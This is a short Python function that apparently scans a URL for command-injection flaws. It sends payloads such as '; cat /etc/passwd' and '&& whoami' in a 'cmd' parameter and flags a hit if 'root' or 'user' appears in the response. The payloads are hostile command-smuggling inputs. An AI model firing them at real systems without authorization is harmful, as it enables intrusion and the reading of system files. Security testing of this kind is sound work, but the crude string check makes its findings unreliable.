import requests

def scan(url):
    print(f"[*] Checking Command Injection vulnerability at: {url}")
    command_injection_payloads = ['; ls', '| ls', '& dir', '; cat /etc/passwd', '&& whoami']
    results = []
    
    for payload in command_injection_payloads:
        response = requests.get(f"{url}?cmd={payload}")
        
        if "root" in response.text or "user" in response.text:
            results.append(f"Command Injection vulnerability detected with payload: {payload}")
    
    return results if results else "No Command Injection vulnerability detected"
